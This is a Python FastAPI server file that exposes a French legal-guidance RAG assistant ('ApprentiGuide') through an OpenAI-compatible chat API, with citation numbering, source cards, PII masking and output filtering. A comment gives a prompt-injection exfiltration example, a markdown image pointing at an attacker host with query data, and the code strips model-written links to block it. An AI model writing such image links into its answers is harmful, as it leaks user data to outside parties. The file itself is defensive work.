"""OpenAI-compatible API in front of the pipeline, so any chat interface (Open WebUI) can use ApprentiGuide.

Run from the repository root:
    uvicorn api:app --app-dir app --host 127.0.0.1 --port 8001
then add http://localhost:8001/v1 (or http://host.docker.internal:8001/v1 from Docker) as an OpenAI
connection in Open WebUI: the model "apprentiguide" appears in the list.

Each request runs the same pipeline as eval.py and ui.py. Follow-up questions are made complete from the
conversation first. Nothing is stored for the model "apprentiguide": the conversation lives in the chat interface
only. The model "apprentiguide-agent" keeps its state, memory, outbox and log on this computer (app/api_agent.py).
"""
import json
import re
import time
import uuid

from fastapi import FastAPI, File, Form, Header, HTTPException, UploadFile
from fastapi.middleware.trustedhost import TrustedHostMiddleware
from fastapi.responses import StreamingResponse
from pydantic import BaseModel, Field

import guardrail
import pipeline
from pipeline import display_heading, display_name, source_link

MODEL_ID = "apprentiguide"
AGENT_ID = "apprentiguide-agent"      # the LangGraph agent (app/api_agent.py), loaded on its first request
app = FastAPI(title="ApprentiGuide")
# Only requests addressed to this computer (host.docker.internal: Open WebUI in Docker). A web page that points its
# own domain at 127.0.0.1 (DNS rebinding) sends that domain as Host and is refused.
app.add_middleware(TrustedHostMiddleware, allowed_hosts=["127.0.0.1", "localhost", "host.docker.internal"])


def text_of(content) -> str:
    """Message content as text (Open WebUI may send a list of parts)."""
    if isinstance(content, list):
        return " ".join(p.get("text", "") for p in content if isinstance(p, dict))
    return content or ""


def chat_title(task: str, limit: int = 50) -> str:
    """Title of a conversation in the sidebar: the start of the user's first question, cut on a word.
    No model call: titles must not use the answer quota."""
    match = re.search(r"USER:\s*(.+)", task)
    first = re.sub(r"\s+", " ", match.group(1)).strip().rstrip("?").strip() if match else ""
    if not first:
        return "ApprentiGuide"
    if len(first) > limit:
        first = first[:limit].rsplit(" ", 1)[0] + "…"
    return first[0].upper() + first[1:]


def interface_task(question: str) -> str | None:
    """Open WebUI also asks the model for a chat title, tags or follow-up suggestions ("### Task:").
    Those must not go through retrieval and the answer model: answered here, at no cost."""
    if "### Task:" not in question:
        return None
    lower = question.lower()
    if "title" in lower:
        return json.dumps({"title": chat_title(question)}, ensure_ascii=False)
    if "follow" in lower:
        return json.dumps({"follow_ups": []})
    if "tags" in lower:
        return json.dumps({"tags": [{"name": "apprentissage"}]})
    return ""


MODEL_SOURCES_LINE = re.compile(r"\n\s*(\*\*)?sources?\s*(\*\*)?\s*:.*\Z", re.I | re.S)
# The model's own sources line: "Sources :", "**Sources**" or "Sources" alone on its line.
SOURCES_START = re.compile(r"\n\s*(\*\*)?sources?\s*(\*\*)?\s*(:|\n|$)", re.I)


def held_back(text: str) -> str:
    """Text safe to show while the model writes: a last line that may still become "Sources" waits."""
    last = text[text.rfind("\n") + 1:]
    word = last.strip().strip("*").lower()
    if "\n" in text and (last.strip() and not word or word and "sources".startswith(word[:7])):
        return text[:text.rfind("\n") + 1]  # "**" alone may be the start of "**Sources**"
    head = word.rstrip(" :")
    if head and any(label.startswith(head) for label in ("à demander", "a demander", "to ask")):
        return text[:text.rfind("\n") + 1]  # may become the "whom to ask" label, shown in bold once complete
    return text


# The "whom to ask" line of prompt v3 (rule 6), shown with its label in bold on its own line (display only).
ASK_LINE = re.compile(r"(?m)^[ \t]*\**[ \t]*(À demander|A demander|To ask)[ \t]*\**[ \t]*:[ \t]*\**[ \t]*")


# Links and images written by the model itself are not shown: an image is fetched by the browser as soon as it
# is displayed, so an injected "![](https://attacker/?q=...)" would send data out (the "lethal trifecta" of the
# course: remove the way out). The only links shown are built from the database (versions line, cards).
MD_IMAGE = re.compile(r"!\[[^\]]*\]\([^)]*\)")
MD_LINK = re.compile(r"\[([^\]]*)\]\((?:https?:|www\.|//)[^)]*\)")
HTML_TAG = re.compile(r"<\s*(?:img|a|iframe|script|link|source|video|audio)\b[^>]*>|</\s*a\s*>", re.I)
AUTOLINK = re.compile(r"<(https?://[^>\s]+)>")


def _hold_open_link(text: str) -> str:
    """Cut a link, image or tag that may still be opening at the end of a streamed text."""
    lt = text.rfind("<")
    if lt >= 0 and ">" not in text[lt:]:
        text = text[:lt]
    if text.endswith("!"):
        text = text[:-1]
    br = text.rfind("[")
    if br >= 0:
        tail = text[br:]
        close = tail.find("]")
        # "[x" or "[x]" or "[x](..." not yet closed: it may still become a link
        if close < 0 or close == len(tail) - 1 or (tail[close + 1] == "(" and ")" not in tail[close:]):
            text = text[:br - 1] if br > 0 and text[br - 1] == "!" else text[:br]
    return text


def no_model_links(text: str, final: bool = False) -> str:
    """The model's text without images, links or HTML tags (the link text is kept). While streaming, an
    image or link not yet closed waits, so nothing is shown and then taken back."""
    if not final:
        text = _hold_open_link(text)
    text = MD_IMAGE.sub("", text)
    text = MD_LINK.sub(lambda m: m.group(1), text)
    text = AUTOLINK.sub(lambda m: m.group(1).split("//", 1)[-1].split("/", 1)[0], text)
    return HTML_TAG.sub("", text)


def inert(text: str) -> str:
    """Model text in which no image, link, reference definition or tag can still be written: the patterns of
    no_model_links miss reference-style and nested syntax. For complete texts only, before our own links are added."""
    text = re.sub(r"!+\[", "[", text).replace("](", "] (").replace("]:", "] :")
    return re.sub(r"<(?=[A-Za-z/!?])", "‹", text)


def bold_ask(text: str) -> str:
    return ASK_LINE.sub(lambda m: "**To ask:** " if m.group(1) == "To ask" else "**À demander :** ", text)


# Em dashes in the model's answer read as ", " (display only: the evaluated text is unchanged).
DASH = re.compile(r"\s*\u2014\s*")


def no_dashes(text: str) -> str:
    """Prefix-stable while streaming: trailing spaces (also no-break ones, which models put before a dash)
    wait, so "X —" then "X — Y" give "X," then "X, Y"."""
    return DASH.sub(", ", re.sub(r"[^\S\n]+\Z", "", text))


def footer(lang: str = "fr", cited: list[dict] = ()) -> str:
    """Source and date of the texts (the attribution the Licence Ouverte asks for; the licence itself is named in
    the README) and what to do before deciding, in words a student understands."""
    date = french_date(str(pipeline.CFG.get("corpus_snapshot", "")))
    school = [bool(not c.get("url")) for c in cited]  # the school regulations have no public page
    if not cited:  # NOT FOUND: no text was used, and the message already says which texts were searched
        return ""
    if lang == "en":
        origin = ("From the school regulations" if school and all(school) else
                  f"From the official texts (Légifrance, Service-Public.fr, up to date as of {date})"
                  + (" and the school regulations" if any(school) else ""))
        return f"\n\n---\n*{origin}. Before you decide, check with your school or HR.*"
    origin = ("Tiré du règlement de l'école" if school and all(school) else
              f"Tiré des textes officiels (Légifrance, Service-Public.fr, à jour au {date})"
              + (" et du règlement de l'école" if any(school) else ""))
    return f"\n\n---\n*{origin}. Avant de décider, vérifie avec ton école ou tes RH.*"


WORDS = {"fr": {"sources": "**Sources** :", "school": "Extrait", "fiche": "Fiche", "article": "Article",
                "school_date": " · version du ", "fiche_date": " · mise à jour le ",
                "article_date": " · version en vigueur depuis le ",
                "where": " · document de l'école, à demander à la scolarité"},
         "en": {"sources": "**Sources:**", "school": "Extract", "fiche": "Fact sheet", "article": "Article",
                "school_date": " · version of ", "fiche_date": " · updated on ", "article_date": " · in force since ",
                "where": " · school document, ask the student office for it"}}


def french_date(iso: str | None) -> str:
    return "-".join(reversed(iso.split("-"))).replace("-", "/") if iso else ""


def versions_line(cited: list[dict], links: bool = False, lang: str = "fr") -> str:
    """Under the answer, every cited text with its version (asked by the course): the date the article's
    version came into force (Legifrance), the last update of the fact sheet (Service-Public.fr)."""
    if not cited:
        return ""
    w, items = WORDS.get(lang, WORDS["fr"]), []
    for n, s in enumerate(cited, 1):
        fiche = s["id"].upper().startswith("F")
        school = not s.get("url")  # school regulations: private, no public page
        kind = w["school"] if school else w["fiche"] if fiche else w["article"]
        when = ""
        if s.get("version_date"):
            prefix = w["school_date"] if school else w["fiche_date"] if fiche else w["article_date"]
            when = prefix + french_date(s["version_date"])
        if school:  # "[1] Règlement pédagogique 2025-2026, section 3.3.9 · version du ... · heading"
            heading = f" · {display_heading(s)}" if display_heading(s) else ""
            items.append(f"[{n}] {display_name(s)}{when}{heading}{w['where']}")  # no public page
            continue
        name = source_link(s) if links else s["id"]
        items.append(f"[{n}] {kind} {name} · {s['source_label']}{when}")
    return f"\n\n{w['sources']}  \n" + "  \n".join(items)


def render(out: dict) -> str:
    """Plain Markdown answer for clients that do not stream: the answer, then its sources from the
    database. The model's own "Sources:" line is dropped: the block built from the database replaces it."""
    lang = out.get("lang", "fr")
    text = inert(no_model_links(MODEL_SOURCES_LINE.sub("", out["answer"]).rstrip(), final=True))
    parts = [bold_ask(no_dashes(text))]
    refs = out.get("citations", {})
    if refs.get("cited"):
        parts.append(versions_line(refs["cited"], links=True, lang=lang))  # no source cards outside a chat interface
    if refs.get("invented"):
        parts.append(UNVERIFIED.get(lang, UNVERIFIED["fr"]).format(ids=", ".join(refs["invented"])))
    return "\n".join(parts) + footer(lang, refs.get("cited", []))


SENTENCE_END = re.compile(r"(?<=[.!?;])\s+")


def clean_passage(text: str, citation_id: str) -> tuple[str, str]:
    """(section title, text) of a stored passage: the "Article L6222-35" heading and the entry-into-force
    note ("Nota : ...") removed, spaces normalised."""
    title, _, body = text.partition("\n")
    if not body:
        title, body = "", title
    body = re.split(r"\bNota\s*:", body)[0]
    body = re.sub(r"\s+", " ", body).strip()
    title = "" if title.strip().lower() == f"article {citation_id}".lower() else title.strip()
    return title, body


def excerpt(source: dict, answer: str, keep: int = 2) -> str:
    """What the user reads when opening a source: where it comes from, the sentences closest to the
    sentences of the answer that cite it (bge-m3, local), then the full cleaned text for context."""
    from rag import models
    title, body = clean_passage(" ".join(p["text"] for p in source["passages"]), source["id"])
    sentences = [s for s in SENTENCE_END.split(body) if len(s) > 20]
    claims = [s for s in SENTENCE_END.split(answer) if source["id"].upper() in s.upper()] or [answer]
    if len(sentences) > keep:
        vectors = models.embed([" ".join(claims)] + sentences)
        scores = [sum(a * b for a, b in zip(vectors[0], v)) for v in vectors[1:]]
        best = sorted(sorted(range(len(sentences)), key=lambda i: -scores[i])[:keep])
        key = ("… " if best[0] > 0 else "") + " … ".join(sentences[i] for i in best)
    else:
        key = " ".join(sentences) or body
    kind = ("Fiche" if source["id"].upper().startswith("F")
            else "Extrait" if not source.get("url") else "Article")
    date = f", version du {french_date(source['version_date'])}" if source.get("version_date") else ""
    if not source.get("url"):  # school regulations: readable name, the heading follows as title
        kind, head = "Extrait", f"{display_name(source)}{date}"
    else:
        head = f"{kind} {source['id']} · {source['source_label']}{date}"
    if title:
        head += f"\n{title}"
    full = f"\n\nTexte complet :\n{body}" if key != body else ""
    return f"{head}\n\nCe qui répond à ta question :\n« {key} »{full}"


def source_card(s: dict, answer: str) -> dict:
    """A source as Open WebUI shows it: a numbered card under the answer; opened, the excerpt that supports
    the answer, the label, version date and the link to the full text."""
    link = s["url"] or s["id"]
    name = display_name(s)
    return {"source": {"id": link, "name": name, "url": s["url"]},
            "document": [excerpt(s, answer)],
            "metadata": [{"source": link, "name": name}]}


def numbered(text: str, known: set[str], final: bool = False) -> str:
    """Citations as numbers, [L6222-35] -> [1], in order of first appearance (Open WebUI links [1] to the
    first source card). Ids that were not retrieved stay as written. While streaming, an unclosed bracket
    is held back: "[L62" may become a citation."""
    if not final:
        cut = max(text.rfind("["), text.rfind("【"))
        if cut >= 0 and "]" not in text[cut:] and "】" not in text[cut:]:
            text = text[:cut]
    order: list[str] = []

    def number(match):
        ids = [pipeline.matched_id(i, known) for i in pipeline.cited_ids(match.group(0))]
        if not ids or None in ids:
            return match.group(0)
        for i in ids:
            if i not in order:
                order.append(i)
        return "".join(f"[{order.index(i) + 1}]" for i in ids)
    return pipeline.CITATION.sub(number, text)


STATUS = {
    "fr": {"guard": "Réponse fixe (garde-fou d'entrée)", "history": "Je relis la conversation…",
           "search": "Je cherche dans le Code du travail, le CESEDA et les fiches Service-Public…",
           "none": "Aucun texte ne répond à cette question", "writing": "{n} textes trouvés, je rédige la réponse…",
           "weak": "Les textes trouvés ne répondent pas à cette question", "done": "Réponse fondée sur {n} texte(s)"},
    "en": {"guard": "Fixed answer (input guardrail)", "history": "Reading the conversation…",
           "search": "Searching the Labour Code, the CESEDA and the Service-Public fact sheets…",
           "none": "No text answers this question", "writing": "{n} texts found, writing the answer…",
           "weak": "The texts found do not answer this question", "done": "Answer based on {n} text(s)"},
}


UNVERIFIED = {"fr": "\n\n⚠️ Citation non vérifiée (absente des textes trouvés) : {ids}",
              "en": "\n\n⚠️ Unverified citation (not among the texts found): {ids}"}


def say(key: str, lang: str) -> str:
    return STATUS.get(lang, STATUS["fr"])[key]


def status(text: str, done: bool = False) -> dict:
    return {"event": {"type": "status", "data": {"description": text, "done": done}}}


def answer_events(question: str, history: list[dict]):
    """The pipeline step by step for a chat interface: status lines while searching, the model's reasoning
    and answer as they are written, then the sources as cards. Same decisions as pipeline.answer()."""
    lang = pipeline.language(question, None)  # first guess for the status lines; set again after the rewrite
    check = guardrail.check(question)
    if check.blocked:
        yield {"content": check.message}
        yield status(say("guard", lang), done=True)
        return
    question = check.question
    if history:
        yield status(say("history", lang))
        question = pipeline.standalone(question, history)
    yield status(say("search", lang))
    found = pipeline.retrieve(question)
    lang = pipeline.language(question, found.question_fr if found else None)
    if found is not None and found.abstain:
        yield {"content": pipeline.not_found_message(lang, found.missing_ids) + footer(lang)}
        yield status(say("none", lang), done=True)
        return
    sources = found.sources if found else []
    known = {s["id"].upper() for s in sources}
    yield status(say("writing", lang).format(n=len(known)))
    text, shown, not_found = "", 0, False
    for kind, piece in pipeline.generate_stream(question, sources, found.missing_ids if found else [], lang, history):
        if kind == "reasoning":
            yield {"reasoning": piece}
            continue
        text += piece.replace("【", "[").replace("】", "]")  # the model sometimes writes 【F2918】
        start = text.lstrip()
        if len(start) < 12 and pipeline.NOT_FOUND.startswith(start.upper()[:len(pipeline.NOT_FOUND)]):
            continue  # might be the beginning of NOT FOUND: hold it back
        if start.upper().startswith(pipeline.NOT_FOUND):
            not_found = True
            break
        end = SOURCES_START.search(text)
        visible = bold_ask(no_dashes(numbered(no_model_links(text[:end.start()] if end else held_back(text)), known)))
        visible = visible.rstrip("\n") + ("\n" if visible.endswith("\n") else "")  # no runs of blank lines
        if len(visible) > shown:
            yield {"content": visible[shown:]}
            shown = len(visible)
    if not_found or text.strip().upper().startswith(pipeline.NOT_FOUND):  # also when the stream ends on it
        yield {"content": pipeline.not_found_message(lang, found.missing_ids if found else []) + footer(lang)}
        yield status(say("weak", lang), done=True)
        return
    end = SOURCES_START.search(text)
    answer_text = (text[:end.start()] if end else text).rstrip()
    answer_text = no_model_links(answer_text, final=True)  # no model links or images; an image's alt text is not a citation
    visible = bold_ask(no_dashes(numbered(answer_text, known, final=True)))
    if len(visible) > shown:
        yield {"content": visible[shown:]}
    refs = pipeline.citations(answer_text, sources)
    if not refs["cited"]:
        # The model sometimes cites only in its own final "Sources:" line, which is not shown: its ids are
        # still checked against the retrieved texts, so the cards, versions and referral are not lost.
        refs = pipeline.citations(text, sources)
    for s in refs["cited"]:  # same order as the numbers: order of first citation
        yield {"event": {"type": "source", "data": source_card(s, answer_text)}}
    if referral := pipeline.international_referral(refs, lang):
        yield {"content": referral}
    if refs["invented"]:
        yield {"content": UNVERIFIED.get(lang, UNVERIFIED["fr"]).format(ids=", ".join(refs["invented"]))}
    yield {"content": versions_line(refs["cited"], links=True, lang=lang) + footer(lang, refs["cited"])}
    yield status(say("done", lang).format(n=len(refs["cited"])), done=True)


class Text(BaseModel):
    text: str = Field(max_length=20000)


@app.post("/guardrail")
def input_guardrail(body: Text):
    """The input guardrail for the n8n workflows, so they apply the same rules as the product. A blocked
    question is not returned: only the fixed message to show."""
    check = guardrail.check(body.text)
    return {"blocked": check.blocked is not None, "question": "" if check.blocked else check.question,
            "message": check.message or ""}


@app.post("/filter")
def output_filter(body: Text):
    """A model answer without images, links or HTML tags, before a chat interface shows it."""
    return {"text": inert(no_model_links(body.text, final=True))}


@app.post("/v1/audio/transcriptions")
def transcriptions(file: UploadFile = File(...), model: str = Form(""), language: str | None = Form(None)):
    """Speech-to-text for the chat interface (Open WebUI microphone), OpenAI format: our local Whisper
    (app/voice.py: medium model, voice activity detection, French or English, domain words), instead of
    Open WebUI's default (base model, no VAD, any language). The audio is read in memory, never stored."""
    from voice import transcribe
    heard = transcribe(file.file.read(), (language or "").lower() or None)
    return {"text": heard["text"], "language": heard["language"]}


@app.get("/v1/models")
def models():
    return {"object": "list", "data": [{"id": i, "object": "model", "created": 0, "owned_by": "apprentiguide"}
                                       for i in (MODEL_ID, AGENT_ID)]}


@app.post("/v1/chat/completions")
def chat(body: dict, authorization: str | None = Header(default=None),
         x_openwebui_chat_id: str | None = Header(default=None)):
    messages = [{"role": m.get("role"), "content": text_of(m.get("content"))} for m in body.get("messages", [])]
    users = [i for i, m in enumerate(messages) if m["role"] == "user"]
    if not users:
        raise HTTPException(400, "no user message")
    question = guardrail.mask_pii(messages[users[-1]]["content"])[0]  # before any cloud call
    content = interface_task(question)
    history = [m for m in messages[:users[-1]] if m["role"] in ("user", "assistant")]
    # Previous answers carry sources and the licence line: only the answer text is useful as context.
    history = [{**m, "content": re.split(r"\n\*\*Sources(\*\*|:)|\n\n---\n\*(Text(es :|es consultés|s:|s searched)|Information|Tiré d|From the)|\n\n\*Textes :", m["content"])[0].strip()}
               for m in history]
    # The history goes to the cloud model too (follow-up rewrite): personal data masked first.
    history = [{**m, "content": guardrail.mask_pii(m["content"])[0]} for m in history]
    reply_id, created = f"chatcmpl-{uuid.uuid4().hex[:12]}", int(time.time())
    use_agent = body.get("model") == AGENT_ID
    model_id = AGENT_ID if use_agent else MODEL_ID

    def agent_reply():
        import api_agent
        asked = [guardrail.mask_pii(messages[i]["content"])[0] for i in users]
        shown = next((m["content"] for m in reversed(messages[:users[-1]]) if m["role"] == "assistant"), "")
        return api_agent.reply(asked, x_openwebui_chat_id, shown)

    if not body.get("stream"):
        if content is None and use_agent:
            content = agent_reply()[1]
        elif content is None:
            content = render(pipeline.answer(pipeline.standalone(question, history), history))
        return {"id": reply_id, "object": "chat.completion", "created": created, "model": model_id,
                "choices": [{"index": 0, "message": {"role": "assistant", "content": content},
                             "finish_reason": "stop"}]}
    base = {"id": reply_id, "object": "chat.completion.chunk", "created": created, "model": model_id}

    def sse(delta: dict | None = None, event: dict | None = None, finish: str | None = None) -> str:
        data = {**base, "choices": [] if event else [{"index": 0, "delta": delta or {}, "finish_reason": finish}]}
        if event:
            data["event"] = event
        return f"data: {json.dumps(data, ensure_ascii=False)}\n\n"

    def events():
        if content is not None:  # interface task
            yield sse({"role": "assistant", "content": content})
        elif use_agent:
            yield sse(event=status("L'agent travaille…")["event"])
            steps, answer = agent_reply()
            for step in steps:
                yield sse(event=status(step)["event"])
            yield sse({"content": answer})
            yield sse(event=status(f"Terminé : {len(steps)} étape(s)", done=True)["event"])
        else:
            for item in answer_events(question, history):
                if "event" in item:
                    yield sse(event=item["event"])
                elif "reasoning" in item:
                    yield sse({"reasoning_content": item["reasoning"]})
                else:
                    yield sse({"content": item["content"]})
        yield sse(finish="stop")
        yield "data: [DONE]\n\n"
    return StreamingResponse(events(), media_type="text/event-stream")
